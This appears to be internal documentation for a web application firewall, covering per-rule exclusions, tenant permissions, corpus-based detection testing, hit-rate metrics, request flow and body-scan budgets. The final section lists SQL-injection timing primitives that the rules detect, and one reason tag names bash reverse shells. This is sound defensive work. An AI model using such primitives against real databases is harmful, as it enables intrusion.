A Greek clinical-software vendor's desktop activator phones home from many
residential IPs without sending `User-Agent`, `Accept`, or `Referer`. It
trips `rule_bad_ua` (`waf_rule_id=201`, reason `WAF_BAD_UA:UA_EMPTY+NO_ACCEPT+NO_REFERER:score=4`)
on every check-in. The traffic is legit; the rule is doing exactly what it
should for everyone *else*.

Right answer — narrow path-scoped exclusion of just rule 201:

```
cfm webtop waf exclude add /plexusnet/updates_v4/plexus4activator.php --type path --rule 201
```

Now `rule_bad_ua` keeps firing on every other URL on every other vhost, the
activator URL stops being challenged, and the rest of the WAF still inspects
the request (SQLi, RCE, upload rules, etc. all still apply). Confirm with:

The same activator posts `multipart/form-data` with no boundary, which rule
10033 blocks (`NO_BOUNDARY`) since 2026-12-14, so its node carries a second
entry for that rule, pinned to the vendor's vhost:

```
cfm webtop waf exclude add /plexusnet/updates_v4/plexus4activator.php --type path --rule 10033 --scope iqdevelopment.gr
```

```
cfm webtop waf exclude list
```

Wrong answers, for reference:
- `cfm webtop waf exclude add www.iqdevelopment.gr --type host` — disables the **entire WAF** for that vhost. Way too broad.
- `RULE_201 = disabled` in `[waf]` — turns rule 201 off for every vhost. Worse.
- Editing the rule in `configs/cfm-waf.rules` — rule 201's bot signal is correct in general; the fix is operator-side configuration.

### API

```
GET  /api/v1/waf/exclude/list
POST /api/v1/waf/exclude/add?type=host&value=example.com[&rule_ids=320,3xx,310-317][&scope_hosts=a.com,b.com][&ttl=24h]
POST /api/v1/waf/exclude/add?type=client-host&value=example.com&rule_ids=320&country_in=GR,CY&asn_in=15169
POST /api/v1/waf/exclude/remove?type=path&value=/plexusnet/&rule_ids=201[&scope_hosts=a.com]
```

`ttl` (optional for the operator; `24h`, `90m`, `7d`) makes the entry expire:
it stops matching at that time (the daemon and the edge both check) and is
deleted from the store by the next list read. An add on an entry that already
expires renews it; an add never turns a permanent entry into an expiring one
or back. The list returns `expires_unix` for such an entry.

`rule_ids` is a CSV string in the same spec format as `--rule`. Empty / missing → whole-WAF entry.

`scope_hosts` is a CSV of vhosts to scope the entry to (the API form of
`--scope`). It is honoured only for an admin token; for a scoped token the
effective scope is always the token's own vhost set, so a `scope_hosts` value
from a scoped caller is ignored (it can never widen or redirect the entry).
Empty / missing → admin-global (all vhosts). To remove a scope-qualified
entry, echo the same `scope_hosts` (the list response returns each entry's
`scope_hosts`, so the UI/CLI can round-trip it) — the entry is keyed by its
`(type, value, scope_hosts, rule_ids, country_in, asn_in)` tuple.

`GET /api/v1/waf/exclude/list` returns each entry's `rule_ids` (sorted, deduped) and `scope_hosts` (sorted, deduped) when set; either field is omitted otherwise.

### What a site owner (scoped cPanel token) may write

Decided 2026-11-25; enforced in `scopedWAFExcludeAdd`
(`internal/webdetector/waf_exclude_tenant.go`), never only in the UI. Every
write and remove is logged, written to the site's history
(`waf_exclude_change`) and sent to the notifier (`tenant_waf_exclude`), so
the operator hears of each one.

| Write | Request | Rules |
|---|---|---|
| The site's WAF switch (Vhost controls) | `type=host&value=<own vhost>` | Stored with `keep_critical`: the `WAF_CVE` and `WAF_WEBSHELL` families **keep running** on that site. No expiry. |
| One rule on its site | `type=host&value=<own vhost>&rule_ids=<id>&ttl=` | Exactly one rule id (no list, range or `Nxx`); not a rule of the two kept families (`403`); `ttl` required, 1h to 7d; the vhost must be one the token names itself, not a name a glob of its scope only matches (`403`). |
| One rule on a path of its site | `type=path&value=/path&rule_ids=<id>&ttl=[&scope_hosts=]` | The same, and: a literal path below the site root (no `* ? [ ]`, no `..`); pinned to the token's LITERAL vhosts, `scope_hosts` may only narrow them. |

A path exclude without a rule, a rule exclude without an expiry, and anything
on another account's vhost are refused. One account's sites hold at most 40
live rule excludes and 200 entries in all, the switches included
(`scopedWAFRuleExcludeMax`, `scopedWAFEntryMax`, `429` beyond). Renewing an
entry is always allowed; the same path and rule with another `scope_hosts`
subset is another entry. An add that would move an entry's expiry by less
than an hour changes nothing and notifies nobody. A path value is at most 255
bytes with no control character; a host value is a host name.

On a site whose owner switched the WAF off, the edge still reads the request
(body included) and ClamAV upload scanning follows the site's own Clam
switch; before, both were skipped with the WAF. The counting rules (wp-login
probe, XML-RPC POST burst, auth burst) do not count there at all: their
counters are per client, not per site. A scoped list shows the host entries
on its vhosts and the path entries a scoped token wrote (`by: "scoped"`); an
exclude the operator narrowed to the tenant's site stays the operator's to
see and remove. A scoped remove of a path entry takes the caller's hosts out
of the scoped-written entries on that path and rule.

**The kept families are one list in three places** — Go
`wafTenantKeptFamilies`, Lua `cfm_waf.WAF_TENANT_KEPT_REASONS`, the page
model's `TENANT_KEPT_FAMILIES` — kept equal by
`TestWAFTenantKeptFamilies_LuaParity`. At the edge a `keep_critical` whole-WAF
entry does not skip the WAF: cfm-edge answers `critical`, the WAF runs,
and the verdict has only the hits of those families
(`cfm_waf_tenant_switch_test.lua`). An operator's whole-WAF exclude on the
same host still switches everything off. Whole-WAF entries a
scoped token wrote before this release have no `keep_critical` and stay plain
until the owner switches the WAF back on and off.

### Lua wiring

cfm.lua asks `cfm_waf_excluded.skip_for(host, uri, ours)`, which asks cfm-edge and returns three values: the whole WAF is off (`true`: it is skipped); a set
`{ [101] = true, … }` of the rules that do not count, or nil; and whether only the kept families count (a site owner's switch). No answer is `false, nil, false`.

`cfm_waf.lua` hands `ctx.skip_rule_ids` (a set keyed by integer rule_id) to cfm-edge with the request, whose judge drops a hit of such a rule: it is no part of the verdict, of the hits, or of the log.

cfm.lua's vhost-controls panel still shows the "WAF on/off for this host" toggle, but only counts whole-WAF entries — rule-scoped entries are filtered out so they don't change the toggle state.

### Tests

cfm-edge's `modules/cfm_waf/tests/judge.rs` covers what an exclude does, `scripts/tests/cfm_waf_check_test.lua` that the ids reach it. `internal/webdetector/exclude_store_test.go` covers the matching layer. `internal/webdetector/exclude_rule_ids_test.go` covers the rule-ID-spec parser.

---

## Labelled corpora: BlazeHTTP and GoTestWAF

Hit-rates (next section) say how often a rule fires on real traffic; they
cannot say what the WAF **misses**, and a "noisy" rule may be catching real
attacks. Two labelled corpora answer both. In cfm-edge, after `make package deb`:

```bash
make waf-corpus                                  # this WAF (CFM_DIR=, default ../cfm)
make waf-corpus BASE_DIR=/path/to/cfm-before     # and every request whose answer the change changed
```

It sends each request to a running cfm-edge with CFM's rules (`tools/waf-corpus.py`): nginx's own
reading of it, bodies and uploads included.

- [BlazeHTTP](https://github.com/chaitin/blazehttp): 33,219 benign and 658 attack raw-HTTP
  samples. GPL-3.0: run it, never vendor its samples or code into a repo of ours.
- [GoTestWAF](https://github.com/wallarm/gotestwaf) (MIT) sends each payload through **encoders** and into
  **places** (URL, header, form, multipart, JSON, SOAP, XML, …): 679 attacks. Read it as a detection corpus: its
  benign side is 141 short texts.
- "Caught" is a block or a challenge tier. Each request is a client of its own, so the
  counting rules (501, 502, 512) cannot fire, and all have one `Host`, or 602 would "detect"
  the layout: BlazeHTTP's attacks name an IP literal, its benign samples a hostname.
- `cfm.lua` is not run: no bypass lists, excludes, clearance or traffic rules. A body is read by its rule
  (`waf_should_read_body`) but for the list of paths that are always read.
- **The fleet decides a rule change, not the corpus.** BlazeHTTP's benign side is Chinese traffic, much of it
  telemetry no tenant of ours runs.

### Baseline: 2026-12-29, BlazeHTTP `afc88a94`, GoTestWAF `5daeba07`

cfm-edge's engine 18, 141 rules (with 444 to 446). One attack of each corpus is nginx's 400 and is not counted.

| | BlazeHTTP attack (657) | benign (33,219) | GoTestWAF attack (678) | benign (141) |
|---|---|---|---|---|
| block | 126 (19.2%) | 181 (0.54%) | 30 (4.4%) | 0 |
| block + challenge tiers | 221 (33.6%) | 203 (0.61%) | 156 (23.0%) | 1 (0.7%) |
| any, incl. logonly | 228 (34.7%) | 204 (0.61%) | 197 (29.1%) | 1 (0.7%) |

Before: 32.0% and 0.60% on 2026-11-18, 12.1% and 0.7% on 2026-12-12. Most of the gain is 330
(`rule_xss_body`), a challenge since 2026-12-27: 72 of GoTestWAF's. The last Lua that had every rule decides
as the engine does on 34,696 of the 34,697 (cfm-edge `BENCHMARKS.md`).

- **False positives** are 601 (`rule_ctrl_chars`) but for 25: 178 analytics / telemetry POSTs with
  binary or compressed bodies, 113 of them declared `text/plain`, 36 without a Content-Type, 28
  `application/x-www-form-urlencoded`, 1 `application/json`; 140 are one Chinese video site's. They are a 403
  since 601 blocks (2026-12-29, its ban held). The fleet showed no visitor among 601's hits since November
  (`docs/waf-rules-ledger.md`). The rest: 302 (`rule_xss`) 17, 330 4, and one each of 101, 201, 310, 701
  (arguable labels: a `HEAD` from an MSIE 8 UA, a URL carrying `%00`).
- **`Base64Flat` is 235 of GoTestWAF's attacks, and 1 is caught.** Mostly by design: a parameter holding a base64
  blob is no attack on an app that does not decode it. 87 of them carry a payload that is caught when it
  is written plainly. Without them: 155 of 443 (35.0%).
- **By place**, GoTestWAF's attacks caught of those sent:

  | Place | Caught / sent |
  |---|---|
  | URL param | 48 / 145 |
  | urlencoded form | 32 / 160 |
  | multipart | 31 / 145 |
  | JSON | 22 / 78 |
  | URL path | 14 / 105 |
  | XML body | 6 / 9 |
  | User-Agent | 3 / 9 |
  | header | 0 / 11 |
  | raw request | 0 / 7 |
  | SOAP | 0 / 5 |
  | GraphQL | 0 / 4 |

- **Kinds of which none is caught:** NoSQL (50), LDAP (24), mail (24), SSI (24) and SSTI (24) injection, CRLF (7),
  and the 15 behind padding.

---

## Hit-rate measurement

The "Operating the WAF" section above covers the operator workflow. This
section documents the pipeline.

### Pipeline

```
[ cfm.lua ] every WAF check:
   waf_insp_incr(host)            # 2 shdict.incr ops per request (per-host + global)
   maybe_flush_waf_insp()         # 1 shdict.get; only one worker per minute wins
                                  # the SH:add lock and POSTs the snapshot
                  │
                  ▼  POST /nginx/waf/stats {rows:[{hour_unix, host, count}, ...]}
[ Go bridge ] handleWAFStats → SetWAFStatsHook → engine.RecordWAFInspected
                  │
                  ▼  UPSERT waf_inspected(hour_unix, host) ← absolute count
[ SQLite ] waf_inspected table (sparse, ~240 rows/day per host)
```

Each push carries the **absolute** value of the live shdict counter for the current hour. Repeated pushes for the same `(hour, host)` simply overwrite — `INSERT … ON CONFLICT DO UPDATE`. Lock TTL races are safe (idempotent).

### API: `/api/v1/waf/hit-rates`

```
GET /api/v1/waf/hit-rates?hours=24          # global, 24h
GET /api/v1/waf/hit-rates?hours=168&host=X  # per-vhost, 7 days
```

Response (one row per registered rule, even when `hits=0`):

```json
{
  "hours": 24,
  "host": "",
  "inspected_total": 1500000,
  "rules": [
    {"id": 320, "name": "rule_rce", "group": 3, "group_name": "injection",
     "reason_family": "WAF_RCE", "default_mode": "block",
     "hits": 12, "rate_pct": 0.0008, "promotion_hint": "ok_to_promote"},
    {"id": 101, "name": "rule_traversal", "group": 1, "group_name": "path",
     "hits": 75000, "rate_pct": 5.0, "promotion_hint": "noisy"}
  ]
}
```

Per-rule precision uses `json_extract(payload_json, '$.waf_rule_id')` so families with multiple rules (e.g. all `WAF_AUTH_BURST` tags) are counted separately. Events from before the rule-IDs PR have NULL `waf_rule_id` and are excluded from the per-rule view (they still appear in the legacy `WAFByRule` reason-aggregation).

### Hit log format

Every WAF trigger writes one JSON object per line to `cfm.waf.log`,
carrying enrichment (ASN / country) and the per-request forensic fields
(UA, Referer, Content-Type) that drive FP investigation.

```json
{"ip":"1.2.3.4","host":"example.com","uri":"/admin/upload",
 "method":"POST","action":"block","reason":"WAF_UPLOAD_FNAME:PHTML",
 "waf_rule_id":401,"ttl_sec":3600,
 "ua":"curl/7.81.0","referer":"","ct":"multipart/form-data; boundary=...",
 "asn":12345,"asn_name":"EXAMPLE-AS","country":"US"}
```

### Cost / regression notes

| Path | Cost | Notes |
|---|---|---|
| Per WAF check | ~3-5 µs | Two shdict incr + one get-and-compare; under 1% of the check. |
| Per flush (~1/min cluster-wide) | ~3 µs on the lock winner | Snapshot + RPC run in `ngx.timer.at(0, …)`, off the request path. |
| Per WAF trigger | ~50 µs | JSON encode of the forensic fields + one file write. |
| `/api/v1/waf/hit-rates` | <100 ms typical | `json_extract` is O(events in window); operator-pulled, never on the hot path. |

#### Body-aware scan path (php_wrappers / ssrf_proto / js_proto)

Measured through `_M.check` with the three body-aware rules on. "Plain JSON"
has no `%xx` (the common case); "%-encoded" forces the `url_decode_once` slow
path.

| Body | Content-Type | Effective cap | Per-request CPU |
|---|---|---|---|
| 2 KB plain JSON | application/json | 2 KB | ~10 µs |
| 30 KB plain JSON | text/plain | 2 KB (`other` budget) | ~11 µs |
| 30 KB plain JSON | application/json | 30 KB (`json` budget 32K) | ~71 µs |
| 500 KB plain JSON | application/json | 32 KB (`json` budget) | ~87 µs |
| 30 KB %-encoded | application/json | 30 KB | ~0.6 ms (two table-driven gsub passes) |

The end-to-end ceiling is `CFM_WAF_BODY_MAX_LEN` (default 32768,
`cfm_cfg.lua`). `normalize()` skips the gsub passes when the input has no `%`,
which JSON / multipart bodies almost never carry.

Wire fields are `omitempty` and the table is `CREATE TABLE IF NOT EXISTS`, so
upgrades need no migration. Kill switch: `CFM_WAF_STATS_ENABLE=0` disables the
hit-rate counters and flushing.

---

## Request flow

```
[ nginx: location-level dispatch ]
  ├─ /__cfm_challenge, /__cfm_verify, /cpanelwebcall, /cfm-admin/  → bypass cfm.lua
  ├─ \.(css|js|woff2?|ttf|eot|png|jpe?g|gif|webp|ico|map)$         → bypass cfm.lua, proxy to origin
  └─ everything else                                               ↓
[ access_by_lua: cfm.lua ]
  ├─ Step 0a1 /.well-known/ plain GET/HEAD (no query, no script ext, no WebSocket) → origin (no WAF, no challenge)
  ├─ Step 0b/0c UA emergency, fingerprint deny
  ├─ POST resume
  ├─ Step 0d  cpanel./whm./webmail. + proxy subdomains reach cpsrvd + /cpsess<N>/ API path
  │            (cfm_panel_hosts.is_session_api, a subset of the panel ports' list)
  │                                    → origin (no WAF, no challenge)
  ├─ Step 1   validate cfm_clearance → clearance_allow (no return yet)
  ├─ Step 2   run WAF (always, regardless of clearance)
  │            ├─ block            → exit 403
  │            ├─ challenge + clearance → what the engine says for a cleared client
  │            │                       (high-risk → block; else → logonly)
  │            ├─ challenge no clearance → challenge flow
  │            ├─ logonly          → log + push, then on to Step 2b like a clean request
  │            └─ waf.check raised → fail_open: log, on to Step 2b without the WAF;
  │                                  fail_closed: request_failure (500)
  ├─ Step 2b  honour clearance_allow → refresh cookie, allow origin (return)
  ├─ Step 2.5 forced_challenge for marked locations
  ├─ Step 3   bridge decision (Go side: ip/vhost/rule, fingerprint floor)
  └─ Step 4   allow (micro cache: never for a logonly hit or a WAF error)
```

Key invariants:

1. **WAF runs even with valid clearance** for any request that reaches `cfm.lua`. No dynamic payload reaches origin without inspection — except the two Step 0 carve-outs above (a plain `/.well-known/` fetch: GET / HEAD, no query string, no script extension in the path, no WebSocket handshake — anything else under the prefix is inspected, since 2026-10-09; and the cPanel API endpoints on a panel proxy host, which cpsrvd authenticates itself; FP case 11). The `/.well-known/` carve-out has a second side: the log-driven decision engine excludes the same requests from per-IP scoring (`isWellKnownChallengeExempt`, `engine.go`; both sides run `scripts/tests/fixtures/wellknown_exempt.txt`). Without it a CA's ACME/DCV validator, which hits many domains and many one-time token paths, trips the scanner heuristics and is flagged; under the since-retired per-IP challenge-DNAT that flag redirected the validator and broke SSL issuance. Any path-based challenge exemption needs the same two-sided treatment.
2. **Post-clearance challenge cannot loop.** Conversion happens before the action switch; the `challenge` branch in the WAF hit handler is unreachable when `clearance_allow=true`.
3. **POST replays are safe.** A resumed POST (`cfm_resumed_post`) is treated like any cleared client — `clearance_allow` keys on `clearance_ok` alone. A *cleared* replay runs the WAF (block-tier blocks; a challenge-tier hit is what the verdict says for a cleared client) and then fast-paths to origin at Step 2b, so the stashed save is not lost. An *uncleared* replay that re-triggers a challenge still hits the `block_replayed` safety net (Step 2 challenge branch + Step 3) — the loop it exists to stop.
4. **CFM control endpoints bypass `cfm.lua`.** `/__cfm_challenge`, `/__cfm_verify` are exact-match nginx locations — no WAF, no challenge, no origin.
5. **Static-asset URIs bypass `cfm.lua`** (`.css/.js/.woff2?/.ttf/.eot/.png/.jpe?g/.gif/.webp/.ico/.map`). The `location` block in `cfm-edge.conf` skips the access phase and proxies straight to Apache. `.svg` is NOT in the bypass — it can carry script.

`X-CFM-Action` values for visibility:

| Value | Meaning |
|-------|---------|
| `allow_cookie` | No WAF hit, valid clearance, allowed |
| `logonly` | WAF logonly hit, then allowed by the later steps (until 2026-10-09 a logonly hit went straight to origin, skipping Steps 2.5-3; a later block / challenge / throttle now reports its own value) |
| `logonly_pc` | challenge converted to logonly under clearance, then allowed |
| `waf_error` | the WAF raised under `CFM_FAIL_OPEN` (logged `waf_error`), the request went on uninspected and was allowed by the later steps |
| `waf_no_verdict` | cfm-edge gave no verdict (no engine, or an older one still running): the request went on uninspected and was allowed by the later steps |
| `block` | Direct WAF block |
| `block_pc` | challenge converted to block under clearance + high-risk reason |
| `challenge` | WAF challenge, no clearance |
| `challenge_resume` | Challenge with POST-resume token (logged `up=cfm_challenge_resume`, never the origin's `cfm_apache`) |
| `block_replayed` | UNCLEARED POST replay re-triggered a challenge → 403 (a cleared replay is converted / fast-pathed instead) |
| `challenge_forced` | nginx-marked location forced challenge |

### Which request bodies the WAF reads (`cfm.lua` `waf_should_read_body`)

NATIVE: where a host is `whole` in `/etc/cfm-edge/cfm-middle.conf`, cfm-edge reads them by the same rules (its `NATIVE-FLOW.md`, step 5.6; `modules/cfm_flow/src/body.rs`, tested against
this Lua's own answers). Elsewhere `cfm.lua` decides, and `edge_health` `native-flow` counts whether cfm-edge would have read and asked the same (`body_same`, `body_differ`).

- **POST to an allowlisted path** (`.php`, `/wp-admin/`, `/wp-json/`, `/?wc-ajax=`, … — the list in
  `waf_should_read_body`): always read.
- **Any other POST/PUT/PATCH:** read when the Content-Type is inspectable (form, JSON, XML,
  multipart, `text/*`, or none at all) and the Content-Length is at most
  `CFM_WAF_BODY_READ_MAX_CL` (1 MiB).
- **POST on `location /` with no Content-Length (chunked, HTTP/2) or a larger one** (since
  2026-10-09): read too, because nginx buffers that location's bodies anyway (the conf sets
  `$cfm_body_buffered`). Only the first `CFM_WAF_BODY_MAX_LEN` (32 KB) is ever scanned.
  These bodies (and a `/?wc-ajax=` body the size / Content-Type rule would not have read, on a
  path off the allowlist, and a Magento SOAP body whose Content-Type is not inspectable) are
  **enforced like any other since 2026-12-22**: every rule acts at its own mode, bans included.
  Until then they were in burn-in. Read over 8 days on the 8 nodes (2026-12-15..22): 365 such
  bodies of 12.9 M, 0 would have been blocked or challenged, 1 logonly hit (418, a scanner's
  `POST /phpinfo`); the sampled ones were webmail attachments and customers' photo uploads to
  shops. A challenged body over the replay limit (512 KB) is lost, as on any other path.
  The way back to the burn-in (`body_buffered_enforce = false`, a second pass of the WAF) was
  used on no node and was removed on 2026-12-29; the key, left in a file, does nothing.
- **Any other method** (DELETE, GET, … since 2026-12-31): read as a PUT's, only with a Content-Length above 0. No rule is asked about it
  but 448 ("A body that no POST sent"). As with a POST, whoever announces a body and does not send it waits for it (`client_body_timeout`) before CFM answers.
- A body whose length nobody said (chunked, HTTP/2, HTTP/3) is read like any other since lua-nginx-module 0.10.32, HTTP/3's too, and by cfm-edge itself. An older module could not read one of HTTP/3: it went on
  unread, with a `waf_body_unread` line (one a minute per IP); `cfm.lua` still has that way out, and under `CFM_FAIL_OPEN=0` the 500 for a body that the old gate would have read.

---

## Upstream interception — when traffic never reaches the WAF

The WAF, the challenge engine and the edge access log see only traffic that
reaches the edge listener. In full-DNAT mode: packet on 80/443 →
`inet cfm_redirect` prerouting DNATs it to 9080/9043 → edge proxy →
`cfm.lua`. **Anything that diverts the packet before our DNAT chain hides it
from the whole L7 stack** (no access-log line, no WAF, no challenge) while the
site keeps working, because the interceptor still proxies to Apache. It is
silent: you notice only by looking for log lines that are not there.

| Interceptor | Where | Effect |
|---|---|---|
| Entries in `/etc/cfm/cfm.dnat_bypass` | `inet cfm_redirect` itself, accept before the dport rules | Listed source IPs go straight to Apache. See `docs/dnat-bypass.md`. |
| **Imunify360 WebShield** | `ip nat` / `ip6 nat` PREROUTING at `dstnat` (-100), iptables-nft | DNATs matched sources (its `i360.ipv4.remote_proxy_static` set holds Cloudflare's ranges) to WebShield, which proxies to Apache. Runs *before* `cfm_redirect` when CFM is at `dstnat + 1` (-99, the default "Imunify-first" mode). |
| `NOTRACK` / `-j CT --notrack` in raw PREROUTING | raw (-300) | Untracked connections skip NAT, so the packet lands on Apache:443. A side effect of "keep CDN traffic out of conntrack" scripts. |

**Seen in production (2026-08-04).** On a cPanel host with CFM (DNAT, -99)
and Imunify360, Cloudflare-proxied domains produced no edge log lines, while
the same request forced to the origin IP (`curl --resolve`) was logged and
inspected. WebShield took every Cloudflare-sourced packet at -100; by -99 the
dport was no longer 80/443. `cfm.dnat_bypass` was empty and the edge conf
(realip from `CF-Connecting-IP`, `trusted_proxies.conf`) was correct.

### Diagnosis recipe

```bash
# 0) Our own chain first: bypass entries + priority
cfm dnat bypass list
cfm dnat                       # note "priority -99" vs "-101" in the State line
nft list table inet cfm_redirect

# 1) Everyone hooked at prerouting, in priority order (lowest runs first)
nft list ruleset | grep -B4 'hook prerouting'

# 2) Who intercepts by source? Look for DNAT/REDIRECT with a src match-set,
#    and check the packet counters climb while you curl through the CDN
iptables -t nat -L PREROUTING -n -v --line-numbers

# 3) Which ipsets hold the CDN ranges (Cloudflare: 173.245.48.0/20,
#    104.16.0.0/13, 172.64.0.0/13, 162.158.0.0/15, 198.41.128.0/17, ...)
ipset list i360.ipv4.remote_proxy_static 2>/dev/null | head

# 4) The one-shot verdict: curl through the CDN and see which PROCESS
#    owns the connection from the CDN edge IP
ss -tnp | grep <cdn-edge-ip>
#   httpd on :443            → NAT skipped entirely (notrack / raw accept)
#   imunify webshield nginx  → WebShield interception (check its logs too:
#                              /var/log/imunify360-webshield/)
#   cfm-edge on :9043        → traffic reaches us; problem is elsewhere
```

### Remedies

Pick who fronts web traffic; both stacks cannot do it for the same packet.

- **CFM-first:** `NFT_DNAT_PRIORITY = -101` in `/etc/cfm/cfm.conf`, then
  `cfm dnat on` (or restart cfm). A bare `cfm dnat on --priority -101` lasts
  only until the next restart, reboot or failsafe recovery, which apply
  cfm.conf's value. All traffic, CDN-sourced included, then flows through the
  edge with the real client IP from `CF-Connecting-IP`. WebShield stops
  seeing web traffic; CFM's challenge replaces its graylist challenge on
  80/443. `edge_health` check H (`web-dnat-order`) warns when a DNAT runs
  ahead while WebShield serves real traffic.
- **Imunify-first (-99, the default):** CDN-sourced traffic is served and
  logged by WebShield, not CFM. By design in this mode, not a CFM logging bug.
- **Disable WebShield** (`imunify360-agent config update
  '{"WEBSHIELD": {"enable": false}}'`): removes the -100 interception and
  keeps the rest of Imunify, so CDN traffic reaches CFM even at -99.

**"Never block Cloudflare" done right** needs no NAT-level exemption; CDN
traffic *should* pass through the edge:
- L4 never-block: CDN ranges in `cfm.ignore` (no automatic ban, no port opened)
  or `cfm.allow` (every port opened); neither hides traffic from the WAF.
- Real client IP: `real_ip_header CF-Connecting-IP` + `trusted_proxies.conf`
  at the edge; scoring, challenge and WAF then apply to the client.
- **Never put CDN ranges in `cfm.dnat_bypass`** (it is for cluster peers /
  WHM transfer sources, `docs/dnat-bypass.md`), and never exempt them from
  NAT / conntrack: either silently disables L7 inspection for every request
  via the CDN, so an attacker only has to put a domain behind Cloudflare to
  bypass the WAF.

---

## Configuration

| Var | Default | Allowed | Notes |
|-----|---------|---------|-------|
| `CFM_WAF_AFTER_CLEARANCE_CHALLENGE` | `logonly` | `block`, `logonly` | What a challenge becomes under clearance for noisy reasons. `challenge` is rejected. |
| `CFM_WAF_AFTER_CLEARANCE_HIGH_RISK` | `block` | `block`, `logonly` | What a challenge becomes under clearance for high-risk reasons. |
| `CFM_WAF_BODY_MAX_LEN` | `32768` | int bytes | Upstream body-read cap (`cfm_cfg.lua`). End-to-end ceiling for body-aware rules — see `body_scan_budget` below. Lowering it below the largest budget shrinks that budget too. |

#### `CFG.body_scan_budget` (Content-Type-keyed body scan budget)

The rules on the query together with the body (in cfm-edge's engine) read a normalized `args & body` string. The engine is given the body's budget with each request. Each request picks its byte budget from `CFG.body_scan_budget` based on the request's `Content-Type`:

| Key | Default | Matches |
|---|---|---|
| `urlencoded` | `8192`  | `application/x-www-form-urlencoded` |
| `json`       | `32768` | a `json` subtype or `+json` suffix (`application/json`, `application/vnd.api+json`, `text/json`; since 2026-10-09, before that `application/json` only) |
| `multipart`  | `16384` | `multipart/form-data` |
| `xml`        | `16384` | an `xml` subtype or `+xml` suffix (`application/xml`, `text/xml`, `application/soap+xml`) |
| `other`      | `2048`  | Everything else (incl. unset / unknown / `text/plain`) |

Every type the header names counts and the largest budget wins (since 2026-10-09), so a
parameter naming another type (`application/json; x=multipart/form-data`) never shrinks it.

**A longer body, asked about twice** (`CFG.body_scan_wide`, 32768; since 2026-12-29). Where a body
is longer than its budget and nothing blocked, the engine is asked once more, last, with as much of it as `cfm.lua` holds.
What only the second question finds is one hit of 427 (a form or multipart) or 428 (any other type), **`logonly` whatever
any mode is**: `WAF_PADDED:WIDE:<ids>` names the rules, and an evidence line their tags (`[cfm_waf] evidence rule=427 …
value="wide=301:SQLI len=<bytes>"`). The first question, and what is done with its answer, stay as they were, and an error in the second
one costs it nothing (`kind=waf_wide_error`; after three the worker asks it no more). A rule that is excluded
or `disabled` is not named, and an exclude of 427 / 428 ends it for a site.

- **303 reads past the budget itself** (since its rev 2, 2027-01-02): it looks for `__proto__` in all that is held of a body, 32 KB. Past the budget
  it wants the word as an attack has it, `JS_PROTO_DEEP`: in a path behind a `:`, in brackets, as the key of a JSON object, or at the start of a field's name.
  The word alone stands in about one of 20 files of the sites themselves (1,072 of 24,118 JavaScript, PHP and JSON files of two nodes, read on 2027-01-02; those shapes in none), so who saves
  a script behind 8 or 16 KB of a form is let be; in the budget the word alone is enough, as before. A `WIDE:303` is then the word as an attack does not write it, or a shape on a site that only logs 303.
  **Before `body_scan_budget` goes up**, the word alone has to keep its reach of today: with 32 KB for it, that script would be a 403.
- **It is a burn-in:** once the hits are read (`scripts/waf_rule_ledger.py look --rules 427,428 --tag WIDE`; behind another hit only the evidence line tells) and no visitor is among
  them, `body_scan_budget` goes up and the second question away.
- **Which rules:** those that read by the budget. 322 to 325 and 327 read 2 KB whatever it is, and the rules of phase
  `body` have limits of their own ("How far each reads is fixed"). On a POST the query is read to 32 KB too, so a hit may be there.
- **What it costs:** a second check of those bodies, 0.3 to 1.3 ms: a form over 8 KB, multipart (most photos) and XML over 16, text over
  2. Of the forms of four nodes on 2026-12-28, 1.7 % were over 8 KB. `BODY_SCAN_WIDE = 0` in `[waf]` turns it off.
- What stands past 32 KB is for 427, 428 and 441 to 443, which read all of it.

That budget caps the **body** side. The query side of the same string gets the request-line
budget (8192) when that is larger (since 2026-10-09; on a GET the "other"
2 KB used to cap it, so query padding hid a payload). A JSON body (by media type, or one
that opens with `{` / `[`) has its printable `\u0020`-`\u007E` and `\/` escapes decoded first
(the engine's `json_unescape_ascii`; `\\` stays one unit, so Gutenberg's `\\u0027` stays text). Control
escapes (`\n`, `\t`, `\u000a` …) are not: the block editor saves a post's newlines as `\n`, and a
multi-line SQL example in a code block would read as an injection.
JSON / XML are matched by subtype or suffix (`/json`, `+json`, `/xml`, `+xml`): an office
document (`vnd.openxmlformats-…`) is a zip and keeps the 2 KB budget.

The `util.body_budget(headers)` helper falls back to `body_scan_budget.other`, then `2048`, whatever is missing there, so it cannot fail on every body-aware request.

High-risk reason families (matched by `:` prefix) are `HIGH_RISK` in cfm-edge's `modules/cfm_waf/src/judge.rs`, and the few reasons of theirs that are not are beside it (the lists are not copied here).
A reason in this list, when fired with `challenge` action under valid clearance, gets converted to `block` instead of `logonly`. Matched against the prefix before the first `:` so `WAF_RCE:REVERSE_SHELL:BASH_TCP` still hits.

### `IGNORE_IPS` / `IGNORE_NETS` (global allowlist for the Lua self-bypass)

`cfm.lua`'s `is_self_origin(ip)` short-circuits the WAF (and the rest of `cfm.lua`) before any rule runs. It honours three sources:

1. **Loopback / IPv4 link-local** (`127.0.0.0/8`, `::1`, `169.254.0.0/16`) — hard-coded. IPv6 link-local (`fe80::/10`) is **never** self, not even the node's own `fe80::` addresses: once the edge listens on IPv6 ([edge-ipv6.md](edge-ipv6.md)), a host on the same L2 segment could connect from any `fe80::` address and skip WAF, challenge and edge bans.
2. **Local interface IPs** of this box (both firewall engines, checked every minute).
3. **`[global] IGNORE_IPS` / `IGNORE_NETS`** from `detectors.conf`, IPv4 and IPv6. The list the Go challenge engine uses via `SetBypassFunc(ipIgnore.ShouldIgnore)`.

cfm-edge answers (`cfm_tables.addr`), from the edge tables that the daemon writes within seconds of a change (`internal/edgealone`;
cfm-edge `NATIVE-TABLES.md`, "The addresses left alone"). `cfm edge tables find <address>` says what the edge has of one. Without the file only
loopback is left alone, and `edge_health` `native-tables` is critical. The Lua that did it, and its two files: `edge-native/0019-addresses-uploads`.

---

## SQLi blind-family expansion + body scan (rules 301 / 309)

**Why.** A sqlmap scan against the WHMCS ticket form (myip.gr support):
hundreds of tickets, one per payload, all in the urlencoded **body**, which
`rule_sqli` did not read.

**What shipped (2026-06-26):**
1. Both SQLi rules also run over the budgeted `args+body` string
   on POST requests, not only `uri+args`.
2. The time-based / boolean / error-based blind family, split by confidence
   (then in Lua):
   - **301 `rule_sqli`** (`WAF_SQLI`, `block`): the
     DBMS-unique primitives no ordinary word collides with: MSSQL
     `waitfor delay|time`; PostgreSQL `pg_sleep`; Oracle
     `dbms_pipe.receive_message` / `dbms_lock.sleep`; MySQL `now()=sysdate()`
     / `rlike sleep(` / `select sleep(` / `select(sleep(`; error-based `exp(~`;
